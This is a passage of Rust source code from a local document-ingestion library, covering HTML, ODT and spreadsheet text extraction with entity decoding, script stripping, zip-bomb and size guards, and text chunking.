                    0x95 => Some('\u{2022}'),
                    0x96 => Some('\u{2013}'),
                    0x97 => Some('\u{2014}'),
                    0x98 => Some('\u{02DC}'),
                    0x99 => Some('\u{2122}'),
                    0x9A => Some('\u{0161}'),
                    0x9B => Some('\u{203A}'),
                    0x9C => Some('\u{0153}'),
                    0x9E => Some('\u{017E}'),
                    0x9F => Some('\u{0178}'),
                    _ => char::from_u32(code),
                }
            } else {
                char::from_u32(code)
            };
            if let Some(ch) = mapped.filter(|c| *c != '\0') {
                return ch.to_string();
            }
        }
        return format!("&{raw_ref};");
    }

    match raw_ref {
        "lt" => return "<".to_string(),
        "gt" => return ">".to_string(),
        "amp" => return "&".to_string(),
        "apos" => return "'".to_string(),
        "quot" => return "\"".to_string(),
        _ => {}
    }

    if html_entities {
        let resolved = match raw_ref {
            "nbsp" | "ensp" | "emsp" | "thinsp" => Some(" "),
            "zwj" | "zwnj" | "shy" => Some(""),
            "ndash" => Some("\u{2013}"),
            "mdash" => Some("\u{2014}"),
            "hellip" => Some("\u{2026}"),
            "lsquo" => Some("\u{2018}"),
            "rsquo" => Some("\u{2019}"),
            "sbquo" => Some("\u{201A}"),
            "ldquo" => Some("\u{201C}"),
            "rdquo" => Some("\u{201D}"),
            "bdquo" => Some("\u{201E}"),
            "laquo" => Some("\u{00AB}"),
            "raquo" => Some("\u{00BB}"),
            "lsaquo" => Some("\u{2039}"),
            "rsaquo" => Some("\u{203A}"),
            "copy" => Some("\u{00A9}"),
            "reg" => Some("\u{00AE}"),
            "trade" => Some("\u{2122}"),
            "sect" => Some("\u{00A7}"),
            "para" => Some("\u{00B6}"),
            "bull" => Some("\u{2022}"),
            "middot" => Some("\u{00B7}"),
            "dagger" => Some("\u{2020}"),
            "Dagger" => Some("\u{2021}"),
            "deg" => Some("\u{00B0}"),
            "plusmn" => Some("\u{00B1}"),
            "times" => Some("\u{00D7}"),
            "divide" => Some("\u{00F7}"),
            "minus" => Some("\u{2212}"),
            "le" => Some("\u{2264}"),
            "ge" => Some("\u{2265}"),
            "ne" => Some("\u{2260}"),
            "approx" => Some("\u{2248}"),
            "equiv" => Some("\u{2261}"),
            "infin" => Some("\u{221E}"),
            "permil" => Some("\u{2030}"),
            "larr" => Some("\u{2190}"),
            "uarr" => Some("\u{2191}"),
            "rarr" => Some("\u{2192}"),
            "darr" => Some("\u{2193}"),
            "harr" => Some("\u{2194}"),
            "frac14" => Some("\u{00BC}"),
            "frac12" => Some("\u{00BD}"),
            "frac34" => Some("\u{00BE}"),
            "euro" => Some("\u{20AC}"),
            "pound" => Some("\u{00A3}"),
            "yen" => Some("\u{00A5}"),
            "cent" => Some("\u{00A2}"),
            "curren" => Some("\u{00A4}"),
            "iexcl" => Some("\u{00A1}"),
            "iquest" => Some("\u{00BF}"),
            "agrave" => Some("\u{00E0}"),
            "aacute" => Some("\u{00E1}"),
            "acirc" => Some("\u{00E2}"),
            "atilde" => Some("\u{00E3}"),
            "auml" => Some("\u{00E4}"),
            "aring" => Some("\u{00E5}"),
            "aelig" => Some("\u{00E6}"),
            "ccedil" => Some("\u{00E7}"),
            "egrave" => Some("\u{00E8}"),
            "eacute" => Some("\u{00E9}"),
            "ecirc" => Some("\u{00EA}"),
            "euml" => Some("\u{00EB}"),
            "igrave" => Some("\u{00EC}"),
            "iacute" => Some("\u{00ED}"),
            "icirc" => Some("\u{00EE}"),
            "iuml" => Some("\u{00EF}"),
            "ntilde" => Some("\u{00F1}"),
            "ograve" => Some("\u{00F2}"),
            "oacute" => Some("\u{00F3}"),
            "ocirc" => Some("\u{00F4}"),
            "otilde" => Some("\u{00F5}"),
            "ouml" => Some("\u{00F6}"),
            "ugrave" => Some("\u{00F9}"),
            "uacute" => Some("\u{00FA}"),
            "ucirc" => Some("\u{00FB}"),
            "uuml" => Some("\u{00FC}"),
            "yacute" => Some("\u{00FD}"),
            "yuml" => Some("\u{00FF}"),
            "Agrave" => Some("\u{00C0}"),
            "Aacute" => Some("\u{00C1}"),
            "Auml" => Some("\u{00C4}"),
            "Ccedil" => Some("\u{00C7}"),
            "Egrave" => Some("\u{00C8}"),
            "Eacute" => Some("\u{00C9}"),
            "Ntilde" => Some("\u{00D1}"),
            "Ouml" => Some("\u{00D6}"),
            "Uuml" => Some("\u{00DC}"),
            _ => None,
        };
        if let Some(val) = resolved {
            return val.to_string();
        }
    }

    format!("&{raw_ref};")
}

/// Strips HTML comments and `<script>` / `<style>` / `<noscript>` blocks locally without executing or fetching anything.
fn strip_html_ignored_blocks(html: &str) -> String {
    let bytes = html.as_bytes();
    let mut out = String::with_capacity(html.len());
    let mut i = 0usize;

    while i < bytes.len() {
        if bytes[i] == b'<' {
            let rest = &html[i..];
            if rest.starts_with("<!--") {
                if let Some(end_rel) = rest[4..].find("-->") {
                    i += 4 + end_rel + 3;
                } else {
                    break;
                }
                continue;
            }

            let ignored_tag = ["script", "style", "noscript"].iter().copied().find(|tag| {
                let len = tag.len();
                rest.len() > len
                    && rest.as_bytes()[1..]
                        .get(..len)
                        .is_some_and(|s| s.eq_ignore_ascii_case(tag.as_bytes()))
                    && matches!(
                        rest.as_bytes().get(1 + len),
                        Some(b'>' | b'/' | b' ' | b'\t' | b'\n' | b'\r')
                    )
            });

            if let Some(tag) = ignored_tag {
                // Advance past the opening tag `<tag ...>`, respecting quotes.
                let mut j = i + 1 + tag.len();
                let mut quote: Option<u8> = None;
                let mut self_closing = false;
                while j < bytes.len() {
                    let b = bytes[j];
                    if let Some(q) = quote {
                        if b == q {
                            quote = None;
                        }
                    } else if b == b'"' || b == b'\'' {
                        quote = Some(b);
                    } else if b == b'>' {
                        if j > i && bytes[j - 1] == b'/' {
                            self_closing = true;
                        }
                        j += 1;
                        break;
                    }
                    j += 1;
                }
                if self_closing {
                    i = j;
                    continue;
                }
                // Scan until matching `</tag...>` case-insensitively.
                let close_prefix_len = 2 + tag.len();
                let mut k = j;
                let mut found_end = None;
                while k + close_prefix_len <= bytes.len() {
                    if bytes[k] == b'<'
                        && bytes[k + 1] == b'/'
                        && bytes[k + 2..k + close_prefix_len].eq_ignore_ascii_case(tag.as_bytes())
                        && matches!(
                            bytes.get(k + close_prefix_len),
                            Some(b'>' | b' ' | b'\t' | b'\n' | b'\r')
                        )
                    {
                        if let Some(gt_rel) = html[k + close_prefix_len..].find('>') {
                            found_end = Some(k + close_prefix_len + gt_rel + 1);
                            break;
                        }
                    }
                    k += 1;
                }
                if let Some(end_pos) = found_end {
                    i = end_pos;
                    continue;
                } else {
                    break;
                }
            }
        }

        let ch = html[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    out
}

/// Local-only HTML extractor: zero remote fetches, strips `<script>`/`<style>`/`<noscript>`,
/// decodes standard & numeric entities, and emits structured `HtmlSection` blocks.
fn extract_html(
    bytes: &[u8],
    max_extracted_bytes: usize,
) -> Result<Vec<ExtractedBlock>, (IngestionStatus, String)> {
    if bytes.starts_with(b"%PDF-") || bytes.starts_with(b"PK\x03\x04") || bytes.contains(&0) {
        return Err((
            IngestionStatus::EncryptedOrCorrupt,
            "binary/archive bytes supplied with HTML extension".into(),
        ));
    }
    let raw_html = std::str::from_utf8(bytes).map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("invalid UTF-8 HTML: {e}"),
        )
    })?;
    let cleaned = strip_html_ignored_blocks(raw_html);

    let mut reader = XmlReader::from_str(&cleaned);
    {
        let cfg = reader.config_mut();
        cfg.check_end_names = false;
        cfg.allow_unmatched_ends = true;
        cfg.allow_dangling_amp = true;
    }

    let mut blocks = Vec::new();
    let mut current_heading: Option<String> = None;
    let mut section_index = 0usize;
    let mut total_bytes = 0usize;

    let mut active_heading_tag: Option<String> = None;
    let mut active_block_tag: Option<String> = None;
    let mut active_buf = String::new();
    let mut loose_buf = String::new();

    let mut table_depth = 0usize;
    let mut table_headers: Vec<String> = Vec::new();
    let mut table_row_idx = 0usize;
    let mut in_row = false;
    let mut row_cells: Vec<String> = Vec::new();
    let mut in_cell = false;
    let mut cell_buf = String::new();

    let push_block = |blocks: &mut Vec<ExtractedBlock>,
                      total_bytes: &mut usize,
                      section_index: &mut usize,
                      heading: Option<String>,
                      element: String,
                      raw_text: &str,
                      preserve_pre: bool|
     -> Result<(), (IngestionStatus, String)> {
        let normalized = if preserve_pre {
            raw_text.trim().to_string()
        } else {
            normalize_ws(raw_text)
        };
        if normalized.is_empty() {
            return Ok(());
        }
        *total_bytes += normalized.len();
        if *total_bytes > max_extracted_bytes {
            return Err((
                IngestionStatus::Oversized,
                "HTML extracted text exceeds limit".into(),
            ));
        }
        blocks.push(ExtractedBlock {
            text: normalized,
            locator: DocumentLocator::HtmlSection {
                heading,
                section_index: *section_index,
                element,
            },
        });
        *section_index += 1;
        Ok(())
    };

    loop {
        match reader.read_event() {
            Ok(Event::Start(e)) => {
                let tag = String::from_utf8_lossy(e.name().as_ref()).to_ascii_lowercase();
                match tag.as_str() {
                    "h1" | "h2" | "h3" | "h4" | "h5" | "h6" | "title" => {
                        push_block(
                            &mut blocks,
                            &mut total_bytes,
                            &mut section_index,
                            current_heading.clone(),
                            "section".into(),
                            &loose_buf,
                            false,
                        )?;
                        loose_buf.clear();
                        if let Some(prev) = active_block_tag.take() {
                            let preserve_pre = prev == "pre";
                            push_block(
                                &mut blocks,
                                &mut total_bytes,
                                &mut section_index,
                                current_heading.clone(),
                                prev,
                                &active_buf,
                                preserve_pre,
                            )?;
                            active_buf.clear();
                        }
                        active_heading_tag = Some(tag);
                        active_buf.clear();
                    }
                    "p" | "li" | "blockquote" | "pre" | "dt" | "dd" | "figcaption" => {
                        if table_depth == 0 || !in_cell {
                            push_block(
                                &mut blocks,
                                &mut total_bytes,
                                &mut section_index,
                                current_heading.clone(),
                                "section".into(),
                                &loose_buf,
                                false,
                            )?;
                            loose_buf.clear();
                            if let Some(prev) = active_block_tag.take() {
                                let preserve_pre = prev == "pre";
                                push_block(
                                    &mut blocks,
                                    &mut total_bytes,
                                    &mut section_index,
                                    current_heading.clone(),
                                    prev,
                                    &active_buf,
                                    preserve_pre,
                                )?;
                                active_buf.clear();
                            }
                            active_block_tag = Some(tag);
                            active_buf.clear();
                        }
                    }
                    "table" => {
                        push_block(
                            &mut blocks,
                            &mut total_bytes,
                            &mut section_index,
                            current_heading.clone(),
                            "section".into(),
                            &loose_buf,
                            false,
                        )?;
                        loose_buf.clear();
                        table_depth += 1;
                        if table_depth == 1 {
                            table_headers.clear();
                            table_row_idx = 0;
                            in_row = false;
                            in_cell = false;
                            row_cells.clear();
                            cell_buf.clear();
                        }
                    }
                    "tr" if table_depth == 1 => {
                        in_row = true;
                        row_cells.clear();
                        in_cell = false;
                        cell_buf.clear();
                    }
                    "th" | "td" if table_depth == 1 && in_row => {
                        if in_cell {
                            row_cells.push(normalize_ws(&cell_buf));
                            cell_buf.clear();
                        }
                        in_cell = true;
                        cell_buf.clear();
                    }
                    "br" => {
                        if in_cell {
                            cell_buf.push(' ');
                        } else if active_heading_tag.is_some() || active_block_tag.is_some() {
                            active_buf.push(if active_block_tag.as_deref() == Some("pre") {
                                '\n'
                            } else {
                                ' '
                            });
                        } else {
                            loose_buf.push(' ');
                        }
                    }
                    "div" | "section" | "article" | "main" | "header" | "footer" | "aside"
                    | "nav" => {
                        if active_block_tag.is_none() && active_heading_tag.is_none() && !in_cell {
                            push_block(
                                &mut blocks,
                                &mut total_bytes,
                                &mut section_index,
                                current_heading.clone(),
                                "section".into(),
                                &loose_buf,
                                false,
                            )?;
                            loose_buf.clear();
                        }
                    }
                    _ => {}
                }
            }
            Ok(Event::Empty(e)) => {
                let tag = String::from_utf8_lossy(e.name().as_ref()).to_ascii_lowercase();
                if tag == "br" || tag == "hr" {
                    if in_cell {
                        cell_buf.push(' ');
                    } else if active_heading_tag.is_some() || active_block_tag.is_some() {
                        active_buf.push(if active_block_tag.as_deref() == Some("pre") {
                            '\n'
                        } else {
                            ' '
                        });
                    } else if tag == "hr" {
                        push_block(
                            &mut blocks,
                            &mut total_bytes,
                            &mut section_index,
                            current_heading.clone(),
                            "section".into(),
                            &loose_buf,
                            false,
                        )?;
                        loose_buf.clear();
                    } else {
                        loose_buf.push(' ');
                    }
                }
            }
            Ok(Event::End(e)) => {
                let tag = String::from_utf8_lossy(e.name().as_ref()).to_ascii_lowercase();
                match tag.as_str() {
                    "h1" | "h2" | "h3" | "h4" | "h5" | "h6" | "title" => {
                        if active_heading_tag.as_deref() == Some(tag.as_str()) {
                            let h_text = normalize_ws(&active_buf);
                            active_buf.clear();
                            let h_tag = active_heading_tag.take().unwrap();
                            if !h_text.is_empty() {
                                if h_tag != "title" || current_heading.is_none() {
                                    current_heading = Some(h_text.clone());
                                }
                                push_block(
                                    &mut blocks,
                                    &mut total_bytes,
                                    &mut section_index,
                                    current_heading.clone(),
                                    h_tag,
                                    &h_text,
                                    false,
                                )?;
                            }
                        }
                    }
                    "p" | "li" | "blockquote" | "pre" | "dt" | "dd" | "figcaption" => {
                        if active_block_tag.as_deref() == Some(tag.as_str()) {
                            let b_tag = active_block_tag.take().unwrap();
                            let preserve_pre = b_tag == "pre";
                            push_block(
                                &mut blocks,
                                &mut total_bytes,
                                &mut section_index,
                                current_heading.clone(),
                                b_tag,
                                &active_buf,
                                preserve_pre,
                            )?;
                            active_buf.clear();
                        } else if in_cell {
                            cell_buf.push(' ');
                        }
                    }
                    "th" | "td" if table_depth == 1 && in_row && in_cell => {
                        row_cells.push(normalize_ws(&cell_buf));
                        cell_buf.clear();
                        in_cell = false;
                    }
                    "tr" if table_depth == 1 && in_row => {
                        if in_cell {
                            row_cells.push(normalize_ws(&cell_buf));
                            cell_buf.clear();
                            in_cell = false;
                        }
                        if table_row_idx == 0 {
                            table_headers = row_cells.clone();
                        }
                        let formatted =
                            format_table_row_with_headers(table_row_idx, &table_headers, &row_cells);
                        if !formatted.is_empty() {
                            push_block(
                                &mut blocks,
                                &mut total_bytes,
                                &mut section_index,
                                current_heading.clone(),
                                format!("table:row_{table_row_idx}"),
                                &formatted,
                                false,
                            )?;
                        }
                        table_row_idx += 1;
                        row_cells.clear();
                        in_row = false;
                    }
                    "table" if table_depth > 0 => {
                        if table_depth == 1 && in_row {
                            if in_cell {
                                row_cells.push(normalize_ws(&cell_buf));
                                cell_buf.clear();
                                in_cell = false;
                            }
                            if !row_cells.is_empty() {
                                if table_row_idx == 0 {
                                    table_headers = row_cells.clone();
                                }
                                let formatted = format_table_row_with_headers(
                                    table_row_idx,
                                    &table_headers,
                                    &row_cells,
                                );
                                if !formatted.is_empty() {
                                    push_block(
                                        &mut blocks,
                                        &mut total_bytes,
                                        &mut section_index,
                                        current_heading.clone(),
                                        format!("table:row_{table_row_idx}"),
                                        &formatted,
                                        false,
                                    )?;
                                }
                            }
                            in_row = false;
                            row_cells.clear();
                        }
                        table_depth -= 1;
                    }
                    "div" | "section" | "article" | "main" | "body" => {
                        if active_block_tag.is_none() && active_heading_tag.is_none() && !in_cell {
                            push_block(
                                &mut blocks,
                                &mut total_bytes,
                                &mut section_index,
                                current_heading.clone(),
                                "section".into(),
                                &loose_buf,
                                false,
                            )?;
                            loose_buf.clear();
                        }
                    }
                    _ => {}
                }
            }
            Ok(Event::Text(t)) => {
                let s = t.decode().map_err(|e| {
                    (
                        IngestionStatus::EncryptedOrCorrupt,
                        format!("HTML text decode failed: {e}"),
                    )
                })?;
                let target = if in_cell {
                    &mut cell_buf
                } else if active_heading_tag.is_some() || active_block_tag.is_some() {
                    &mut active_buf
                } else {
                    &mut loose_buf
                };
                target.push_str(&s);
                if target.len() > max_extracted_bytes.saturating_mul(2).max(4096) {
                    return Err((
                        IngestionStatus::Oversized,
                        "HTML extracted text exceeds limit".into(),
                    ));
                }
            }
            Ok(Event::CData(c)) => {
                let s = c.decode().map_err(|e| {
                    (
                        IngestionStatus::EncryptedOrCorrupt,
                        format!("HTML CDATA decode failed: {e}"),
                    )
                })?;
                let target = if in_cell {
                    &mut cell_buf
                } else if active_heading_tag.is_some() || active_block_tag.is_some() {
                    &mut active_buf
                } else {
                    &mut loose_buf
                };
                target.push_str(&s);
            }
            Ok(Event::GeneralRef(r)) => {
                let raw_ref = r.decode().map_err(|e| {
                    (
                        IngestionStatus::EncryptedOrCorrupt,
                        format!("HTML entity decode failed: {e}"),
                    )
                })?;
                let decoded = decode_xml_or_html_ref(&raw_ref, true);
                let target = if in_cell {
                    &mut cell_buf
                } else if active_heading_tag.is_some() || active_block_tag.is_some() {
                    &mut active_buf
                } else {
                    &mut loose_buf
                };
                target.push_str(&decoded);
            }
            Ok(Event::Eof) => break,
            Ok(_) => {}
            Err(e) => {
                return Err((
                    IngestionStatus::EncryptedOrCorrupt,
                    format!("HTML parse failed: {e}"),
                ));
            }
        }
    }

    if let Some(h_tag) = active_heading_tag.take() {
        let h_text = normalize_ws(&active_buf);
        if !h_text.is_empty() {
            if h_tag != "title" || current_heading.is_none() {
                current_heading = Some(h_text.clone());
            }
            push_block(
                &mut blocks,
                &mut total_bytes,
                &mut section_index,
                current_heading.clone(),
                h_tag,
                &h_text,
                false,
            )?;
        }
    }
    if let Some(b_tag) = active_block_tag.take() {
        let preserve_pre = b_tag == "pre";
        push_block(
            &mut blocks,
            &mut total_bytes,
            &mut section_index,
            current_heading.clone(),
            b_tag,
            &active_buf,
            preserve_pre,
        )?;
    }
    push_block(
        &mut blocks,
        &mut total_bytes,
        &mut section_index,
        current_heading,
        "section".into(),
        &loose_buf,
        false,
    )?;

    if blocks.is_empty() {
        return Err((
            IngestionStatus::NeedsOcr,
            "HTML contained no extractable text".into(),
        ));
    }
    Ok(blocks)
}

fn local_xml_name(name: &[u8]) -> &[u8] {
    match name.iter().rposition(|b| *b == b':') {
        Some(idx) => &name[idx + 1..],
        None => name,
    }
}

/// Extracts ODT `content.xml` headings, paragraphs, and tables using `zip` + `quick-xml`
/// with zip-bomb, decompression ratio, and `max_extracted_bytes` guards.
fn extract_odt(
    bytes: &[u8],
    max_extracted_bytes: usize,
) -> Result<Vec<ExtractedBlock>, (IngestionStatus, String)> {
    const MAX_ODT_ZIP_ENTRIES: usize = 10_000;
    const MAX_ODT_DECOMPRESSION_RATIO: u64 = 100;
    const ODT_RATIO_GUARD_MIN_BYTES: u64 = 32 * 1024;

    let mut archive = ZipArchive::new(Cursor::new(bytes)).map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("ODT zip parse failed: {e}"),
        )
    })?;
    if archive.len() > MAX_ODT_ZIP_ENTRIES {
        return Err((
            IngestionStatus::Oversized,
            format!(
                "ODT archive entry count {} exceeds limit {MAX_ODT_ZIP_ENTRIES}",
                archive.len()
            ),
        ));
    }

    let mut entry = archive.by_name("content.xml").map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("ODT missing or unreadable content.xml: {e}"),
        )
    })?;

    let compressed_size = entry.compressed_size();
    let declared_size = entry.size();
    let xml_read_limit = (max_extracted_bytes as u64)
        .saturating_mul(8)
        .max(512 * 1024);

    if declared_size > xml_read_limit {
        return Err((
            IngestionStatus::Oversized,
            format!("ODT content.xml declared size {declared_size} exceeds limit {xml_read_limit}"),
        ));
    }
    if declared_size > ODT_RATIO_GUARD_MIN_BYTES
        && (compressed_size == 0 || declared_size / compressed_size > MAX_ODT_DECOMPRESSION_RATIO)
    {
        return Err((
            IngestionStatus::Oversized,
            format!(
                "ODT zip-bomb guard rejected content.xml (declared {declared_size} bytes from {compressed_size} compressed bytes)"
            ),
        ));
    }

    let mut xml_bytes = Vec::with_capacity((declared_size as usize).min(1024 * 1024));
    entry
        .by_ref()
        .take(xml_read_limit.saturating_add(1))
        .read_to_end(&mut xml_bytes)
        .map_err(|e| {
            (
                IngestionStatus::EncryptedOrCorrupt,
                format!("ODT content.xml decompress failed: {e}"),
            )
        })?;

    let actual_size = xml_bytes.len() as u64;
    if actual_size > xml_read_limit {
        return Err((
            IngestionStatus::Oversized,
            format!("ODT content.xml decompressed size exceeds limit {xml_read_limit}"),
        ));
    }
    if actual_size > ODT_RATIO_GUARD_MIN_BYTES
        && (compressed_size == 0 || actual_size / compressed_size > MAX_ODT_DECOMPRESSION_RATIO)
    {
        return Err((
            IngestionStatus::Oversized,
            format!(
                "ODT zip-bomb guard rejected content.xml (decompressed {actual_size} bytes from {compressed_size} compressed bytes)"
            ),
        ));
    }

    let xml_str = std::str::from_utf8(&xml_bytes).map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("ODT content.xml invalid UTF-8: {e}"),
        )
    })?;

    let mut reader = XmlReader::from_str(xml_str);
    let mut blocks = Vec::new();
    let mut current_heading: Option<String> = None;
    let mut para_idx = 0usize;
    let mut total_bytes = 0usize;

    let mut in_heading = false;
    let mut in_paragraph = false;
    let mut text_buf = String::new();

    let mut table_depth = 0usize;
    let mut table_headers: Vec<String> = Vec::new();
    let mut table_row_idx = 0usize;
    let mut in_row = false;
    let mut row_cells: Vec<String> = Vec::new();
    let mut in_cell = false;
    let mut cell_paragraphs: Vec<String> = Vec::new();

    loop {
        match reader.read_event() {
            Ok(Event::Start(e)) => {
                let qname = e.name();
                let local = local_xml_name(qname.as_ref());
                match local {
                    b"table" => {
                        table_depth += 1;
                        if table_depth == 1 {
                            table_headers.clear();
                            table_row_idx = 0;
                            in_row = false;
                            in_cell = false;
                            row_cells.clear();
                            cell_paragraphs.clear();
                        }
                    }
                    b"table-row" if table_depth == 1 => {
                        in_row = true;
                        row_cells.clear();
                    }
                    b"table-cell" | b"covered-table-cell" if table_depth == 1 && in_row => {
                        in_cell = true;
                        cell_paragraphs.clear();
                    }
                    b"h" => {
                        in_heading = true;
                        text_buf.clear();
                    }
                    b"p" => {
                        in_paragraph = true;
                        text_buf.clear();
                    }
                    _ => {}
                }
            }
            Ok(Event::Empty(e)) => {
                let qname = e.name();
                let local = local_xml_name(qname.as_ref());
                match local {
                    b"s" if in_heading || in_paragraph => {
                        let mut count = 1usize;
                        for attr in e.attributes().flatten() {
                            if local_xml_name(attr.key.as_ref()) == b"c" {
                                if let Ok(val) = std::str::from_utf8(&attr.value) {
                                    if let Ok(n) = val.trim().parse::<usize>() {
                                        count = n.min(64);
                                    }
                                }
                            }
                        }
                        for _ in 0..count {
                            text_buf.push(' ');
                        }
                    }
                    b"tab" if in_heading || in_paragraph => text_buf.push('\t'),
                    b"line-break" if in_heading || in_paragraph => text_buf.push('\n'),
                    b"p" if !in_cell => para_idx += 1,
                    b"table-cell" | b"covered-table-cell" if table_depth == 1 && in_row => {
                        row_cells.push(String::new());
                    }
                    _ => {}
                }
            }
            Ok(Event::End(e)) => {
                let qname = e.name();
                let local = local_xml_name(qname.as_ref());
                match local {
                    b"h" | b"p" => {
                        let was_heading = local == b"h";
                        in_heading = false;
                        in_paragraph = false;
                        let trimmed = text_buf.trim().to_string();
                        text_buf.clear();
                        if in_cell {
                            if !trimmed.is_empty() {
                                cell_paragraphs.push(trimmed);
                            }
                        } else {
                            if !trimmed.is_empty() {
                                if was_heading {
                                    current_heading = Some(trimmed.clone());
                                }
                                total_bytes += trimmed.len();
                                if total_bytes > max_extracted_bytes {
                                    return Err((
                                        IngestionStatus::Oversized,
                                        "ODT extracted text exceeds limit".into(),
                                    ));
                                }
                                blocks.push(ExtractedBlock {
                                    text: trimmed,
                                    locator: DocumentLocator::OdtParagraph {
                                        heading: current_heading.clone(),
                                        paragraph_index: para_idx,
                                        table_cell: None,
                                    },
                                });
                            }
                            para_idx += 1;
                        }
                    }
                    b"table-cell" | b"covered-table-cell" if table_depth == 1 && in_row => {
                        row_cells.push(cell_paragraphs.join(" "));
                        cell_paragraphs.clear();
                        in_cell = false;
                    }
                    b"table-row" if table_depth == 1 && in_row => {
                        if table_row_idx == 0 {
                            table_headers = row_cells.clone();
                        }
                        let formatted =
                            format_table_row_with_headers(table_row_idx, &table_headers, &row_cells);
                        if !formatted.trim().is_empty() {
                            total_bytes += formatted.len();
                            if total_bytes > max_extracted_bytes {
                                return Err((
                                    IngestionStatus::Oversized,
                                    "ODT table text exceeds limit".into(),
                                ));
                            }
                            blocks.push(ExtractedBlock {
                                text: formatted,
                                locator: DocumentLocator::OdtParagraph {
                                    heading: current_heading.clone(),
                                    paragraph_index: para_idx,
                                    table_cell: Some(format!("row_{table_row_idx}")),
                                },
                            });
                        }
                        table_row_idx += 1;
                        row_cells.clear();
                        in_row = false;
                    }
                    b"table" if table_depth > 0 => {
                        table_depth -= 1;
                    }
                    _ => {}
                }
            }
            Ok(Event::Text(t)) if in_heading || in_paragraph => {
                let s = t.decode().map_err(|e| {
                    (
                        IngestionStatus::EncryptedOrCorrupt,
                        format!("ODT XML text decode failed: {e}"),
                    )
                })?;
                text_buf.push_str(&s);
                if text_buf.len() > max_extracted_bytes.saturating_mul(2).max(4096) {
                    return Err((
                        IngestionStatus::Oversized,
                        "ODT extracted text exceeds limit".into(),
                    ));
                }
            }
            Ok(Event::CData(c)) if in_heading || in_paragraph => {
                let s = c.decode().map_err(|e| {
                    (
                        IngestionStatus::EncryptedOrCorrupt,
                        format!("ODT XML CDATA decode failed: {e}"),
                    )
                })?;
                text_buf.push_str(&s);
            }
            Ok(Event::GeneralRef(r)) if in_heading || in_paragraph => {
                let raw_ref = r.decode().map_err(|e| {
                    (
                        IngestionStatus::EncryptedOrCorrupt,
                        format!("ODT XML entity decode failed: {e}"),
                    )
                })?;
                text_buf.push_str(&decode_xml_or_html_ref(&raw_ref, false));
            }
            Ok(Event::Eof) => break,
            Ok(_) => {}
            Err(e) => {
                return Err((
                    IngestionStatus::EncryptedOrCorrupt,
                    format!("ODT content.xml parse failed: {e}"),
                ));
            }
        }
    }

    if blocks.is_empty() {
        return Err((
            IngestionStatus::NeedsOcr,
            "ODT contained no extractable text".into(),
        ));
    }
    Ok(blocks)
}

fn collect_paragraph_text(p: &docx_rs::Paragraph) -> String {
    let mut buf = String::new();
    for child in &p.children {
        if let ParagraphChild::Run(run) = child {
            for rc in &run.children {
                match rc {
                    RunChild::Text(t) => buf.push_str(&t.text),
                    RunChild::Tab(_) => buf.push('\t'),
                    RunChild::Break(_) | RunChild::CarriageReturn(_) => buf.push('\n'),
                    _ => {}
                }
            }
        }
    }
    buf
}

fn extract_spreadsheet(
    bytes: &[u8],
    max_extracted_bytes: usize,
) -> Result<Vec<ExtractedBlock>, (IngestionStatus, String)> {
    let mut wb = open_workbook_auto_from_rs(Cursor::new(bytes)).map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("spreadsheet parse failed: {e}"),
        )
    })?;
    let sheet_names = wb.sheet_names().to_vec();
    let mut blocks = Vec::new();
    let mut total_bytes = 0usize;

    for sheet in sheet_names {
        let Ok(range) = wb.worksheet_range(&sheet) else {
            continue;
        };
        let mut headers: Vec<String> = Vec::new();
        for (r_idx, row) in range.rows().enumerate() {
            let cells: Vec<String> = row.iter().map(format_cell_data).collect();
            if r_idx == 0 {
                headers = cells.clone();
                continue;
            }
            let pairs: Vec<String> = cells
                .iter()
                .enumerate()
                .filter(|(_, v)| !v.is_empty())
                .map(|(c_idx, v)| {
                    let h = headers.get(c_idx).map(|s| s.as_str()).unwrap_or("");
                    if h.is_empty() {
                        v.clone()
                    } else {
                        format!("{h}={v}")
                    }
                })
                .collect();
            if pairs.is_empty() {
                continue;
            }
            let line = pairs.join(", ");
            total_bytes += line.len();
            if total_bytes > max_extracted_bytes {
                return Err((
                    IngestionStatus::Oversized,
                    "spreadsheet extracted text exceeds limit".into(),
                ));
            }
            blocks.push(ExtractedBlock {
                text: line,
                locator: DocumentLocator::SpreadsheetRange {
                    sheet: sheet.clone(),
                    cell_range: format!("R{}", r_idx + 1),
                },
            });
        }
    }
    if blocks.is_empty() {
        return Err((
            IngestionStatus::EncryptedOrCorrupt,
            "spreadsheet contained no populated rows".into(),
        ));
    }
    Ok(blocks)
}

fn format_cell_data(d: &Data) -> String {
    match d {
        Data::Empty => String::new(),
        Data::String(s) => s.trim().to_string(),
        Data::Float(f) => format!("{f}"),
        Data::Int(i) => format!("{i}"),
        Data::Bool(b) => format!("{b}"),
        Data::DateTime(dt) => format!("{dt}"),
        Data::DateTimeIso(s) | Data::DurationIso(s) => s.clone(),
        Data::Error(e) => format!("ERR:{e:?}"),
    }
}

fn chunk_extracted_blocks(
    format: SupportedFormat,
    blocks: &[ExtractedBlock],
    max_chars: usize,
) -> Vec<(String, DocumentLocator, usize, usize)> {
    let make_cfg = || {
        ChunkConfig::new(max_chars)
            .with_overlap(max_chars / 6)
            .unwrap_or_else(|_| ChunkConfig::new(max_chars))
    };
    let mut out = Vec::new();
    for block in blocks {
        let pieces: Vec<(usize, &str)> = if format == SupportedFormat::Markdown {
            MarkdownSplitter::new(make_cfg())
                .chunk_indices(&block.text)
                .collect()
        } else {
            TextSplitter::new(make_cfg())
                .chunk_indices(&block.text)
                .collect()
        };
        if pieces.is_empty() && !block.text.trim().is_empty() {
            out.push((block.text.clone(), block.locator.clone(), 0, block.text.len()));
        } else {
            for (start, chunk) in pieces {
                let trimmed = chunk.trim();
                if !trimmed.is_empty() {
                    out.push((
                        trimmed.to_string(),
                        block.locator.clone(),
                        start,
                        start + chunk.len(),
                    ));
                }
            }
        }
    }
    out
}

fn compute_doc_id(canonical_path: &str) -> String {
    let hex = hex_sha256(canonical_path.as_bytes());
    format!("doc_{}", &hex[..16])
}

fn hex_sha256(bytes: &[u8]) -> String {
    let d: [u8; 32] = Sha256::digest(bytes).into();
    d.iter().map(|b| format!("{b:02x}")).collect()
}

/// Debounced filesystem watcher producing rescan/changed-path notifications for `library`.
pub struct LibraryWatcher {
    _debouncer: notify_debouncer_mini::Debouncer<notify_debouncer_mini::notify::RecommendedWatcher>,
